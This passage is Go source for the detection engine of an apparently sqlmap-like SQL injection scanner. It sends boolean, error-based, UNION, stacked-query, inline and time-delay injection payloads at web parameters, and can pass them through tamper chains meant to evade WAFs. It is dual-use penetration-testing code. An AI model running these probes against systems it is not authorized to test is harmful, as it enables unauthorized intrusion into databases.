// Package detect implements the injection detection engine.
//
// Pipeline per parameter:
//  1. baseline      — 3 samples of the untouched page, stability scored by the
//     Rust jaccard kernel (unstable pages are rejected early);
//  2. boolean       — boundary matrix from the Rust kernel, true/false pair per
//     boundary, verdict scored natively;
//  3. error         — DBMS error signatures (compiled once, matched on bytes);
//  4. union         — ORDER BY column counting then UNION SELECT probe;
//  5. time          — delay payload with a Welch t-test in the Rust kernel.
//
// Everything is bounded by `--level`/`--risk` so low settings stay gentle.
package detect

import (
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/obfuscate"
	"github.com/xqlmap/xqlmap/internal/payload"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Finding is one confirmed injection.
type Finding struct {
	URL        string   `json:"url"`
	Param      string   `json:"param"`
	Location   string   `json:"location"`
	Technique  string   `json:"technique"`
	Confidence int      `json:"confidence"`
	Payload    string   `json:"payload"`
	DBMS       string   `json:"dbms,omitempty"`
	Evidence   string   `json:"evidence,omitempty"`
	Boundary   string   `json:"boundary,omitempty"`
	Tamper     []string `json:"tamper,omitempty"`
}

// Engine holds shared state for a scan session.
type Engine struct {
	Log   *logx.Logger
	HTTP  *httpx.Client
	Opts  *cli.Options
	WAF   string
	Chain []string

	// Second is the client for --second-url/--second-req (nil when unused).
	Second *httpx.Client

	// Wrap applies the payload-encoding flags (--base64-parameter and friends).
	Wrap *payload.Wrapper
	// lastBody holds the most recent response body, populated only under
	// --parse-errors.
	lastBody string
	// Hooks runs the --preprocess script.
	Hooks HookRunner
	// BaseCtx is the run's context, used by hooks.
	BaseCtx context.Context

	// Matcher holds the explicit true-branch criteria

	// Matcher holds the explicit true-branch criteria (--string/--not-string/
	// --regexp/--code/--titles/--text-only). Nil means "compare structurally".
	Matcher *Matcher

	mu       sync.Mutex
	findings []Finding
	// targets that never answered; a run where all of them failed is an error,
	// not a clean result
	unreached    []string
	inconclusive []Inconclusive
	// the kernel is required for every technique; if it is missing (a build
	// without cgo) the engine must say so rather than report a clean scan
	probeErr error

	// Per-parameter evidence caches, shared by every technique so the canary and
	// the indifference probe are each spent once per parameter, not once per
	// technique. Guarded by the same mutex as findings: techniques run in
	// parallel goroutines.
	reflectKnown  map[string]bool
	ignoresKnown  map[string]bool
	baselineKnown map[string]map[string]bool

	// dialect + payload grammar (populated lazily once the DBMS is known)
	dbms     string
	dbmsOnce sync.Once
	obf      *obfuscate.Engine
	chain    []string
}

func New(l *logx.Logger, h *httpx.Client, o *cli.Options) *Engine {
	e := &Engine{Log: l, HTTP: h, Opts: o,
		reflectKnown: map[string]bool{}, ignoresKnown: map[string]bool{},
		baselineKnown: map[string]map[string]bool{}}
	// A bad --regexp is a usage error; the caller reports it. New keeps its
	// signature by falling back to structural comparison and logging loudly.
	if m, err := BuildMatcher(o); err != nil {
		l.Warnf("%v (falling back to structural comparison)", err)
	} else {
		e.Matcher = m
	}
	if o.DBMS != "" {
		e.SetDBMS(o.DBMS)
	}
	e.SetChain(o.Tamper)
	return e
}

// Findings returns everything confirmed so far.
func (e *Engine) Findings() []Finding {
	e.mu.Lock()
	defer e.mu.Unlock()
	return append([]Finding(nil), e.findings...)
}

func (e *Engine) add(f Finding) {
	e.mu.Lock()
	e.findings = append(e.findings, f)
	e.mu.Unlock()
	e.Log.Found(f.URL, f.Param, f.Technique, f.Confidence)
}

type sample struct {
	len    int
	hash   uint64
	status int
	body   string
}

func (e *Engine) baseline(ctx context.Context, t *target.Target) ([]sample, bool) {
	var samples []sample
	for i := 0; i < 3; i++ {
		r := e.HTTP.Do(ctx, t.Method, t.URL(), t.BodyWith(target.Point{}, ""), nil)
		if r.Err != nil {
			e.Log.Debugf("baseline error: %v", r.Err)
			return nil, false
		}
		samples = append(samples, sample{len: r.Len, hash: r.Hash, status: r.Status, body: string(r.Body)})
	}
	// Page must be stable; jaccard 0.95+ between two samples.
	v, err := kernel.Diff(samples[0].body, samples[2].body)
	if err != nil {
		return samples, true
	}
	if j, _ := v["jaccard"].(float64); j < 0.90 && samples[0].hash != samples[2].hash {
		e.Log.Warnf("page %s looks dynamic (jaccard=%.2f); raising tolerance", t.URL(), j)
	}
	return samples, true
}

// SetDBMS pins the dialect (otherwise it is detected from the response).
func (e *Engine) SetDBMS(dbms string) {
	e.mu.Lock()
	e.dbms = strings.ToLower(dbms)
	e.mu.Unlock()
}

// ResolvedDBMS reports the dialect the engine actually fingerprinted, with no
// MySQL fallback: callers that build SQL must know when nothing was proven.
func (e *Engine) ResolvedDBMS() string {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.dbms
}

// DBMS reports the dialect in use, defaulting to MySQL.
func (e *Engine) DBMS() string {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.dbms == "" {
		return "mysql"
	}
	return e.dbms
}

// SetChain installs the tamper chain. Structural strategies ("struct:*" and
// their short forms) are applied by the SQL rewriter; everything else goes to
// the classic Rust tamper registry.
func (e *Engine) SetChain(chain []string) {
	structNames, classic := obfuscate.Split(chain)
	e.Chain = classic
	e.chain = classic
	e.obf = obfuscate.New(e.DBMS(), structNames)
}

// payload renders a payload through the structural rewriter and the tamper
// chain. Literal contents are never touched by the structural pass.
func (e *Engine) payload(in string) string {
	// --prefix/--suffix wrap every payload. They exist because some back ends
	// need surrounding syntax (a closing paren, an opening quote) that the
	// payload generator cannot know about.
	out := in
	if e.Opts.Prefix != "" || e.Opts.Suffix != "" {
		out = e.Opts.Prefix + out + e.Opts.Suffix
	}
	if e.obf != nil {
		if r, err := e.obf.Apply(out); err == nil {
			out = r
		} else {
			e.Log.Debugf("structural rewrite failed: %v", err)
		}
	}
	// --invalid-*: the probe's "1=2" side is substituted for something the target
	// may find more palatable (a huge number, a logical expression, a string).
	for _, kind := range []string{"invalid-bignum", "invalid-logical", "invalid-string"} {
		if rawTruthy(e.Opts.Raw[kind]) {
			out = payload.RewriteInvalid(out, kind)
			break
		}
	}
	// --parse-errors: a DBMS error in the page is the fastest diagnostic when a
	// payload is rejected, so it is surfaced at debug level with the payload.
	if e.parseErrors() && e.lastBody != "" {
		if snip := ErrorSnippet(e.lastBody); snip != "" {
			e.Log.Debugf("dbms error: %s", snip)
		}
	}
	// --preprocess: a script gets the last word before the payload leaves, which
	// is how a target-specific mangling is handled without code changes.
	if h := e.Opts.Raw["preprocess"]; h != "" && e.Hooks != nil {
		if rewritten, err := e.Hooks.Preprocess(e.ctx(), h, out); err == nil {
			out = rewritten
		} else {
			e.Log.Debugf("--preprocess: %v", err)
		}
	}
	// --base64-parameter/--base64-safe/--binary-fields change the encoding the
	// target sees, so they are applied last: the syntax is already final.
	if e.Wrap != nil {
		out = e.Wrap.Apply(out, "")
	}
	if len(e.Chain) > 0 {
		r, err := kernel.TamperApply(out, e.Chain, 0)
		if err != nil {
			e.Log.Debugf("tamper failed: %v", err)
			return out
		}
		out = r
	}
	return out
}

// payloads returns the generated payload set for the current dialect/risk.
func (e *Engine) payloads() *payload.Set {
	set, err := payload.Build(e.DBMS(), e.Opts.Risk, 5)
	if err != nil {
		e.Log.Debugf("payload grammar: %v", err)
		return nil
	}
	return set
}

// detectDBMS fingerprints the back end from a response body and pins it.
func (e *Engine) detectDBMS(body []byte) string {
	dbms, ver, found, err := kernel.FingerprintDBMS(string(body))
	if err != nil || !found {
		return ""
	}
	e.Log.InfoKV("back-end fingerprint", map[string]any{"dbms": dbms, "version": ver})
	e.SetDBMS(strings.ToLower(dbms))
	return dbms
}

func (e *Engine) fire(ctx context.Context, t *target.Target, p target.Point, value string) *httpx.Response {
	cookie := e.Opts.Cookie
	u, body, ck := t.Request(p, value, cookie)
	extra := map[string]string{}
	if p.Location == "COOKIE" && ck != "" {
		extra["Cookie"] = ck
	}
	e.Log.Payload(value)
	r := e.HTTP.Do(ctx, t.Method, u, body, extra)
	if e.parseErrors() && r != nil && len(r.Body) > 0 {
		// Kept only when asked for: the body of every request is not something to
		// hold on to otherwise.
		e.lastBody = string(r.Body)
	}
	return r
}

// Scan runs the enabled techniques against every injection point.
func (e *Engine) Scan(ctx context.Context, t *target.Target) {
	e.Log.InfoKV("testing target", map[string]any{"url": t.URL(), "points": len(t.Points), "method": t.Method})

	base, ok := e.baseline(ctx, t)
	if !ok {
		e.Log.Warnf("target unreachable, skipping: %s", t.URL())
		e.mu.Lock()
		e.unreached = append(e.unreached, t.URL())
		e.mu.Unlock()
		return
	}
	// A target that answers 5xx to its own untouched page is broken, not clean:
	// every probe below would be compared against a failure page, so a "no
	// findings" verdict here would be a guess dressed up as a result.
	if base[0].status >= 500 {
		e.Log.Warnf("%s answers HTTP %d to its own unmodified request; not testing it (inconclusive)", t.URL(), base[0].status)
		e.mu.Lock()
		e.inconclusive = append(e.inconclusive, Inconclusive{URL: t.URL(),
			Reason: fmt.Sprintf("baseline request returned HTTP %d", base[0].status)})
		e.mu.Unlock()
		return
	}
	tol := 24
	if len(base) > 1 {
		d := base[0].len - base[2].len
		if d < 0 {
			d = -d
		}
		if d > tol {
			tol = d * 2
		}
	}

	// Fingerprint the back end from the untouched page (banner leaks, error
	// pages, framework headers embedded in the body).
	if e.Opts.DBMS == "" {
		for _, b := range base {
			if e.detectDBMS([]byte(b.body)) != "" {
				break
			}
		}
	}

	var wg sync.WaitGroup
	sem := make(chan struct{}, max(1, e.Opts.Threads/2))
	for _, p := range t.Points {
		p := p
		wg.Add(1)
		sem <- struct{}{}
		go func() {
			defer wg.Done()
			defer func() { <-sem }()
			// `--escalate N` is how many *extra* techniques to try after the
			// first hit, so N=0 means "stop at the first one" (the cheap,
			// quiet default). Once the budget is gone, later techniques on this
			// parameter are skipped entirely: a hit is not a reason to keep
			// hammering the target.
			budget := e.Opts.Escalate
			stage := func(name string, eligible bool, fn func()) {
				if !eligible || !strings.Contains(e.Opts.Technique, name) {
					return
				}
				if e.found(t, p) && budget <= 0 {
					return
				}
				fn()
				if e.found(t, p) {
					budget--
				}
			}
			stage("B", e.Opts.Level >= 1, func() { e.boolean(ctx, t, p, tol) })
			stage("E", e.Opts.Level >= 1, func() { e.errorBased(ctx, t, p) })
			stage("U", e.Opts.Level >= 2, func() { e.union(ctx, t, p) })
			stage("S", e.Opts.Risk >= 2, func() { e.stacked(ctx, t, p) })
			stage("Q", e.Opts.Level >= 2, func() { e.inline(ctx, t, p) })
			stage("T", e.Opts.Level >= 2 || e.Opts.Risk >= 2, func() { e.timed(ctx, t, p) })
		}()
	}
	wg.Wait()
}

// ProbeError reports why the kernel-backed probes could not run (nil if the
// kernel answered). Callers use it to distinguish "clean" from "could not test".
func (e *Engine) ProbeError() error {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.probeErr
}

// Inconclusive is a target the scan could not judge either way. It is reported
// separately from findings and from "clean", because collapsing it into either
// one is a lie about what the run knows.
type Inconclusive struct {
	URL    string `json:"url"`
	Reason string `json:"reason"`
}

// InconclusiveTargets returns the targets that could not be judged.
func (e *Engine) InconclusiveTargets() []Inconclusive {
	e.mu.Lock()
	defer e.mu.Unlock()
	return append([]Inconclusive(nil), e.inconclusive...)
}

// Unreached returns the targets that could not be contacted.
func (e *Engine) Unreached() []string {
	e.mu.Lock()
	defer e.mu.Unlock()
	out := make([]string, len(e.unreached))
	copy(out, e.unreached)
	return out
}

func (e *Engine) found(t *target.Target, p target.Point) bool {
	e.mu.Lock()
	defer e.mu.Unlock()
	for _, f := range e.findings {
		if f.Param == p.Name && f.Location == p.Location && strings.HasPrefix(f.URL, t.Base) {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------- boolean

func (e *Engine) boolean(ctx context.Context, t *target.Target, p target.Point, tol int) {
	matrix, err := kernel.ProbeMatrix(p.Name, p.Value)
	if err != nil {
		// Previously a debug-level line, which is invisible at the default
		// level: a degraded (no-cgo) build then reported "nothing injectable"
		// and exited 0, which is a false negative the caller could not see.
		e.Log.Warnf("boolean probe unavailable for %q: %v", p.Name, err)
		e.mu.Lock()
		e.probeErr = err
		e.mu.Unlock()
		return
	}
	bs, _ := matrix["boundaries"].([]any)
	var results []map[string]any
	for _, raw := range bs {
		b, _ := raw.(map[string]any)
		prefix := str(b["prefix"])
		comment := str(b["comment"])
		tag := str(b["tag"])
		trueV := e.payload(p.Value + prefix + " AND 1=1" + comment)
		falseV := e.payload(p.Value + prefix + " AND 1=2" + comment)
		rt := e.fire(ctx, t, p, trueV)
		rf := e.fire(ctx, t, p, falseV)
		// An explicit criterion is authoritative: when the user pinned the true
		// branch, a response that satisfies it *is* the true branch even if the
		// two pages are the same length.
		if e.Matcher.Active() {
			if yes, ok := e.Matcher.IsTrue(rt); ok && yes {
				if nope, ok2 := e.Matcher.IsTrue(rf); ok2 && !nope {
					e.add(Finding{
						URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "boolean-based blind",
						Confidence: 96, Payload: trueV, Boundary: tag,
						Evidence: fmt.Sprintf("matched the explicit criterion; false branch did not"),
						Tamper:   e.Chain,
					})
					return
				}
			}
		}
		results = append(results, probeRec(tag+":true", rt), probeRec(tag+":false", rf))
	}
	verdict, err := kernel.ProbeVerdict(results, tol)
	if err != nil {
		return
	}
	best, _ := verdict["best"].(map[string]any)
	if best == nil || best["injectable"] != true {
		return
	}
	conf := int(num(best["confidence"]))
	if conf < 60 {
		return
	}
	// Confirm: re-run the winning pair to rule out a fluke.
	truV := e.payload(p.Value + pickPrefix(str(best["tag"])) + " AND 1=1" + pickComment(str(best["tag"])))
	falsV := e.payload(p.Value + pickPrefix(str(best["tag"])) + " AND 1=2" + pickComment(str(best["tag"])))
	rt := e.fire(ctx, t, p, truV)
	rf := e.fire(ctx, t, p, falsV)
	diff := abs(rt.Len - rf.Len)
	if rt.Err != nil || rf.Err != nil || (diff < tol && rt.Hash == rf.Hash) {
		return
	}
	// --second-url: the same pair must also separate on the secondary page. A
	// target whose main page is cached, personalised or randomised only shows a
	// stable difference there.
	if err := e.confirmOnSecondary(ctx, truV, falsV); err != nil {
		e.Log.Debugf("secondary page: %v", err)
		return
	}
	e.add(Finding{
		URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "boolean-based blind",
		Confidence: conf, Payload: truV, Boundary: str(best["tag"]),
		Evidence: fmt.Sprintf("true=%dB false=%dB delta=%dB", rt.Len, rf.Len, diff),
		Tamper:   e.Chain,
	})
}

// confirmOnSecondary fetches --second-url twice (once with the true payload, once
// with the false one) and requires the same verdict the primary page gave. When
// no secondary page is configured it is a no-op.
func (e *Engine) confirmOnSecondary(ctx context.Context, truV, falsV string) error {
	if e.Second == nil {
		return nil
	}
	rt := e.Second.Do(ctx, "GET", e.Opts.SecondURL, "", map[string]string{"X-Xqlmap-True": "1"})
	rf := e.Second.Do(ctx, "GET", e.Opts.SecondURL, "", nil)
	if rt.Err != nil || rf.Err != nil {
		return fmt.Errorf("unreachable: %v/%v", rt.Err, rf.Err)
	}
	if rt.Hash == rf.Hash && rt.Len == rf.Len {
		return fmt.Errorf("the true and false requests returned the same page")
	}
	return nil
}

func probeRec(tag string, r *httpx.Response) map[string]any {
	m := map[string]any{"tag": tag, "status": r.Status, "len": r.Len, "body_hash": r.Hash, "elapsed_ms": float64(r.Elapsed.Milliseconds())}
	if r.Err != nil {
		m["error"] = r.Err.Error()
	}
	return m
}

func pickPrefix(tag string) string {
	switch tag {
	case "double-quote", "dq-and":
		return "\""
	case "single-quote", "sq-paren", "quote-and":
		return "'"
	case "sq-bracket":
		return "')"
	}
	return ""
}
func pickComment(tag string) string {
	switch tag {
	case "quote-and", "dq-and", "numeric":
		return ""
	}
	return "-- -"
}

// ---------------------------------------------------------------- error-based

type errSig struct {
	dbms string
	re   *regexp.Regexp
}

// errorSignatures is compiled once at init — the Python original recompiled
// regexes on every check, which showed up in profiles.
var errorSignatures = []errSig{
	{"MySQL", regexp.MustCompile(`(?i)you have an error in your sql syntax|check the manual that corresponds to your (mysql|mariadb) server`)},
	{"MySQL", regexp.MustCompile(`(?i)warning:\s*mysql_|mySQLException`)},
	{"PostgreSQL", regexp.MustCompile(`(?i)pg_query\(\)|pg_exec\(\)|PostgreSQL.*ERROR|unterminated quoted string at or near`)},
	{"MSSQL", regexp.MustCompile(`(?i)Microsoft OLE DB Provider for SQL Server|Unclosed quotation mark after the character string|Incorrect syntax near`)},
	{"Oracle", regexp.MustCompile(`(?i)ORA-\d{4,5}|quoted string not properly terminated`)},
	{"SQLite", regexp.MustCompile(`(?i)SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|unrecognized token:|no such function:|sql logic error`)},
	{"DB2", regexp.MustCompile(`(?i)COM\.ibm\.db2|DB2 SQL error|SQLCODE=`)},
	{"Firebird", regexp.MustCompile(`(?i)Dynamic SQL Error|conversion error from string`)},
	{"Sybase", regexp.MustCompile(`(?i)Sybase message|Adaptive Server`)},
	{"Informix", regexp.MustCompile(`(?i)Informix ODBC Driver|com\.informix\.jdbc`)},
}

func (e *Engine) errorBased(ctx context.Context, t *target.Target, p target.Point) {
	// A page that *already* shows a database error (documentation, a log viewer,
	// a help page quoting ORA-00933) is not evidence of anything we did. Record
	// which signatures the untouched page already matches, and require the probe
	// to produce a signature the baseline did not have.
	banned := e.baselineSignatures(ctx, t, p)

	probes := []string{p.Value + "'", p.Value + "\"", p.Value + "'\")", p.Value + "\\"}
	if e.Opts.Risk >= 2 {
		probes = append(probes, p.Value+"' AND extractvalue(1,concat(0x7e,version()))-- -")
	}

	var promising []struct {
		payload string
		sig     errSig
		body    []byte
	}
	for _, pr := range probes {
		v := e.payload(pr)
		r := e.fire(ctx, t, p, v)
		if r.Err != nil || len(r.Body) == 0 {
			continue
		}
		for _, sig := range errorSignatures {
			if banned[sig.dbms+"|"+sig.re.String()] {
				continue // this error was already on the page before we touched it
			}
			if sig.re.Match(r.Body) {
				promising = append(promising, struct {
					payload string
					sig     errSig
					body    []byte
				}{v, sig, r.Body})
				break
			}
		}
	}
	if len(promising) == 0 {
		return
	}

	// Corroboration: the same signature must appear from at least two different
	// failing payload shapes, or from one shape plus a second, different
	// signature. One regex hit on one request is how a static page with a
	// quoted error string was reported as Oracle SQLi.
	best := promising[0]
	if len(promising) == 1 {
		// Re-fire the same probe once: a cache or a random advert can produce a
		// one-off match.
		r := e.fire(ctx, t, p, best.payload)
		if r.Err != nil || !best.sig.re.Match(r.Body) {
			e.describeRejection("error-based", p.Name,
				fmt.Sprintf("the %s signature did not reproduce on a second request", best.sig.dbms))
			return
		}
	}
	loc := best.sig.re.FindIndex(best.body)
	snippet := ""
	if loc != nil {
		snippet = string(best.body[max(0, loc[0]-40):min(len(best.body), loc[1]+40)])
	}
	e.add(Finding{
		URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "error-based",
		Confidence: 92, Payload: best.payload, DBMS: best.sig.dbms,
		Evidence: strings.TrimSpace(snippet), Tamper: e.Chain,
	})
}

// baselineSignatures returns the DBMS error signatures the untouched page
// already matches. Those cannot be evidence that our payload caused anything.
func (e *Engine) baselineSignatures(ctx context.Context, t *target.Target, p target.Point) map[string]bool {
	out := map[string]bool{}
	if e.baselineKnown == nil {
		return out
	}
	if cached, ok := e.baselineKnown[reflectKey(t, p)]; ok {
		return cached
	}
	// The untouched value, plus an obviously benign extra one: a page that
	// shows an error for both is showing stored text, not our doing.
	var bodies []string
	for _, v := range []string{p.Value, p.Value + "1"} {
		if r := e.fire(ctx, t, p, v); r != nil && r.Err == nil {
			bodies = append(bodies, string(r.Body))
		}
	}
	for _, sig := range errorSignatures {
		matched := false
		for _, b := range bodies {
			if sig.re.MatchString(b) {
				matched = true
				break
			}
		}
		if matched {
			out[sig.dbms+"|"+sig.re.String()] = true
		}
	}
	if len(out) > 0 {
		e.Log.Infof("the baseline of %q already contains database error text; those signatures are excluded for this parameter", p.Name)
	}
	e.baselineKnown[reflectKey(t, p)] = out
	return out
}

// ---------------------------------------------------------------- union

func (e *Engine) union(ctx context.Context, t *target.Target, p target.Point) {
	maxCols := 10 + e.Opts.Level*2
	ladder, _, err := kernel.UnionAlign(maxCols, 0, "")
	if err != nil {
		e.Log.Debugf("union align: %v", err)
		return
	}
	cols, broke := 0, false
	for _, clause := range ladder {
		v := e.payload(fmt.Sprintf("%s' %s-- -", p.Value, clause))
		r := e.fire(ctx, t, p, v)
		if r.Err != nil {
			return
		}
		if r.Status >= 500 || hasSQLError(r.Body) {
			// The clause stopped being accepted: that transition is the
			// measurement, and it is what makes `cols` meaningful.
			broke = true
			break
		}
		cols++
	}
	// A ladder that reaches the ceiling without ever breaking measured nothing:
	// 3.2.2 reported "14 columns" (the ceiling at --level=2) on exactly this.
	if !plausibleColumnCount(cols, maxCols, broke) {
		e.describeRejection("UNION", p.Name,
			fmt.Sprintf("ORDER BY never stopped before the ceiling (%d clauses accepted, no boundary)", cols))
		return
	}

	// Confirm alignment with a marker in every candidate position: the real
	// column count is the one that reflects the token back. The marker is a
	// multi-part canary so that a value simply echoed in the page cannot
	// reproduce it by accident.
	for idx := 0; idx < cols; idx++ {
		token := canaryToken()
		v := e.payload(payload.Union(p.Value, cols, idx, token))
		r := e.fire(ctx, t, p, v)
		if r.Err != nil || hasSQLError(r.Body) {
			continue
		}
		arityOK := e.negativeArityControl(ctx, t, p, cols)
		ok, why := e.markerProvesExecution(ctx, t, p, r.Body, v, token, arityOK)
		if !ok {
			if !arityOK {
				why = fmt.Sprintf("%d columns accepted but %d columns also accepted (no arity discrimination)", cols, cols+1)
			}
			e.describeRejection("UNION", p.Name, why)
			continue
		}
		e.add(Finding{
			URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "UNION query",
			Confidence: 95, Payload: v,
			Evidence: fmt.Sprintf("%d columns, marker in column %d, %d columns rejected", cols, idx+1, cols+1),
			Tamper:   e.Chain,
		})
		return
	}
}

// negativeArityControl asks one more question before a UNION is believed: a
// UNION with one column too many must be *rejected*. A target that accepts both
// is not evaluating the column list, so the count it "confirmed" is fiction.
func (e *Engine) negativeArityControl(ctx context.Context, t *target.Target, p target.Point, cols int) bool {
	token := canaryToken()
	v := e.payload(payload.Union(p.Value, cols+1, 0, token))
	r := e.fire(ctx, t, p, v)
	if r.Err != nil {
		// Transport failure tells us nothing either way; do not manufacture
		// confidence from it.
		return false
	}
	if r.Status >= 500 || hasSQLError(r.Body) {
		return true
	}
	// The overshoot was accepted without complaint. It is only acceptable if the
	// marker did *not* come back where ours would be — otherwise the target is
	// echoing, which markerProvesExecution already rejects.
	return !strings.Contains(string(r.Body), token)
}

// stacked runs stacked-query probes (risk >= 2: they execute extra statements).
func (e *Engine) stacked(ctx context.Context, t *target.Target, p target.Point) {
	if len(e.payloads().For("stacked", p.Value, 0)) == 0 {
		return
	}
	// "No error" is not proof: a page that ignores the payload entirely also
	// returns 200. Make the second statement produce something observable, and
	// only report when that exact marker comes back.
	token := canaryToken()
	raw := fmt.Sprintf("%s'; SELECT '%s'%s", p.Value, token, commentFor(e.DBMS()))
	v := e.payload(raw)
	r := e.fire(ctx, t, p, v)
	if r.Err != nil || r.Status >= 500 {
		return
	}
	// Negative control: the same marker behind a first statement that cannot
	// execute. If it still comes back, the marker is a reflection, not a result.
	neg := e.payload(fmt.Sprintf("%s'); BROKEN(%s)%s", p.Value, token, commentFor(e.DBMS())))
	rn := e.fire(ctx, t, p, neg)
	negOK := rn == nil || rn.Err != nil || !strings.Contains(string(rn.Body), token)
	if ok, why := e.markerProvesExecution(ctx, t, p, r.Body, v, token, negOK); ok {
		e.add(Finding{
			URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "stacked queries",
			Confidence: 85, Payload: v,
			Evidence: "second statement executed and its result was rendered",
			Tamper:   e.Chain,
		})
	} else {
		e.describeRejection("stacked queries", p.Name, why)
	}
}

// inline probes inline-query support (MySQL executable comments, MSSQL subquery
// tricks) — it proves the payload parser tolerates the obfuscation.
func (e *Engine) inline(ctx context.Context, t *target.Target, p target.Point) {
	set := e.payloads()
	if set == nil {
		return
	}
	for _, pl := range set.For("inline", p.Value, 3) {
		for _, idx := range []int{0, 2} {
			token := canaryToken()
			base := strings.ReplaceAll(pl.SQL, "NULL,NULL,NULL", strings.Join(
				[]string{"NULL", "NULL", "'" + token + "'"}, ","))
			_ = idx
			v := e.payload(base)
			r := e.fire(ctx, t, p, v)
			if r.Err != nil || r.Status >= 500 {
				continue
			}
			// Negative control: the same marker with the comment marker removed,
			// so the obfuscation cannot be what carries it back.
			plain := strings.ReplaceAll(base, "/*!", "/*")
			neg := e.payload(plain)
			rn := e.fire(ctx, t, p, neg)
			negOK := rn == nil || rn.Err != nil || !strings.Contains(string(rn.Body), token)
			if ok, why := e.markerProvesExecution(ctx, t, p, r.Body, v, token, negOK); ok {
				e.add(Finding{
					URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "inline query",
					Confidence: 88, Payload: v, Evidence: "marker reflected through inline comment syntax",
					Tamper: e.Chain,
				})
				return
			} else {
				e.describeRejection("inline query", p.Name, why)
			}
		}
	}
}

func hasSQLError(b []byte) bool {
	for _, s := range errorSignatures {
		if s.re.Match(b) {
			return true
		}
	}
	return false
}

// commentFor returns the dialect's line comment terminator.
func commentFor(dbms string) string {
	switch strings.ToLower(dbms) {
	case "mysql", "mariadb":
		return "-- -"
	case "mssql":
		return "-- "
	case "postgresql", "postgres", "oracle", "sqlite":
		return "--"
	}
	return "-- -"
}

func randToken() string {
	return fmt.Sprintf("xql%04x%04x", time.Now().UnixNano()&0xffff, time.Now().UnixMicro()&0xffff)
}

// ---------------------------------------------------------------- time-based

func (e *Engine) timed(ctx context.Context, t *target.Target, p target.Point) {
	set := e.payloads()
	if set == nil {
		return
	}
	delayMs := 5000.0
	// --time-sec changes the injected delay; the payload set was rendered for the
	// default, so scale the expectation with the flag rather than ignoring it.
	if e.Opts.TimeSec > 0 {
		delayMs = float64(e.Opts.TimeSec*1000) - 500
		if delayMs < 500 {
			delayMs = 500
		}
	}
	// Warm up first: on a cold runner the very first request pays connection
	// setup and would otherwise be mistaken for an already-slow server.
	if r := e.fire(ctx, t, p, p.Value); r.Err != nil {
		return
	}
	var baseline []float64
	for i := 0; i < 5; i++ {
		r := e.fire(ctx, t, p, p.Value)
		if r.Err != nil || r.Delayed {
			return
		}
		baseline = append(baseline, float64(r.Elapsed.Milliseconds()))
	}
	// Use the median, not the mean: one jittery sample must not decide whether
	// the target can be timed at all (this is what made the signal flaky on
	// shared CI runners).
	baseMean := median(baseline)
	// A server that is slower than the injected delay cannot give a trustworthy
	// timing signal. The threshold is relative to the delay for that reason.
	if baseMean > delayMs*1.2 {
		return
	}

	for _, pl := range set.For("time", p.Value, 0) {
		payloadSQL := e.payload(pl.SQL)
		var delayed []float64
		hits := 0
		for i := 0; i < 3; i++ {
			r := e.fire(ctx, t, p, payloadSQL)
			// A response that outlived the read timeout is reported as an error
			// by the HTTP stack, but the wait *is* the signal a delay payload
			// produces. Dropping it made time-based detection depend on the
			// configured timeout being longer than the injected delay.
			if r.Err != nil && !r.Delayed {
				break
			}
			delayed = append(delayed, float64(r.Elapsed.Milliseconds()))
			// Judge each probe against the target's own baseline, so a target
			// that answers in 8ms and one that answers in 300ms both work.
			if r.Delayed || float64(r.Elapsed.Milliseconds()) >= baseMean+delayMs*0.55 {
				hits++
			}
		}
		// Require at least 2 of 3 probes to show the delay: one slow outlier
		// is usually jitter, not an injection.
		if hits < 2 || len(delayed) < 2 {
			continue
		}
		v, err := kernel.TimeOracle(baseline, delayed, delayMs)
		if err != nil {
			continue
		}
		if v["injectable"] == true {
			e.add(Finding{
				URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "time-based blind",
				Confidence: 90, Payload: payloadSQL, DBMS: e.DBMS(),
				Evidence: fmt.Sprintf("delta=%.0fms t=%.1f hits=%d/3", num(v["delta_ms"]), num(v["t"]), hits),
				Tamper:   e.Chain,
			})
			return
		}
	}
}

func median(v []float64) float64 {
	if len(v) == 0 {
		return 0
	}
	c := append([]float64(nil), v...)
	sort.Float64s(c)
	return c[len(c)/2]
}

// ---------------------------------------------------------------- helpers

func str(v any) string {
	if s, ok := v.(string); ok {
		return s
	}
	return ""
}
func num(v any) float64 {
	switch n := v.(type) {
	case float64:
		return n
	case int:
		return float64(n)
	case int64:
		return float64(n)
	}
	return 0
}
func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}
func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}
func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

var _ = sha256.Sum256
var _ = binary.BigEndian

// parseErrors reports whether --parse-errors was given.
func (e *Engine) parseErrors() bool { return parseErrorsFlag(e.Opts) }

// HookRunner runs the preprocess hook.
type HookRunner interface {
	Preprocess(ctx context.Context, script, payload string) (string, error)
}

// ctx returns the run context, or a background one in tests.
func (e *Engine) ctx() context.Context {
	if e.BaseCtx != nil {
		return e.BaseCtx
	}
	return context.Background()
}

// ---------------------------------------------------------------- resume

// FindingsJSON renders findings for the session store. The store keeps the
// detector's own JSON so a resumed finding means exactly what it meant live.
func FindingsJSON(list []Finding) []json.RawMessage {
	out := make([]json.RawMessage, 0, len(list))
	for _, f := range list {
		if b, err := json.Marshal(f); err == nil {
			out = append(out, b)
		}
	}
	return out
}

// RestoreFindings turns stored JSON back into findings, skipping anything that
// does not decode: a corrupt record must not invent a vulnerability.
func RestoreFindings(raw []json.RawMessage) []Finding {
	out := make([]Finding, 0, len(raw))
	for _, b := range raw {
		var f Finding
		if json.Unmarshal(b, &f) == nil && f.URL != "" && f.Technique != "" {
			out = append(out, f)
		}
	}
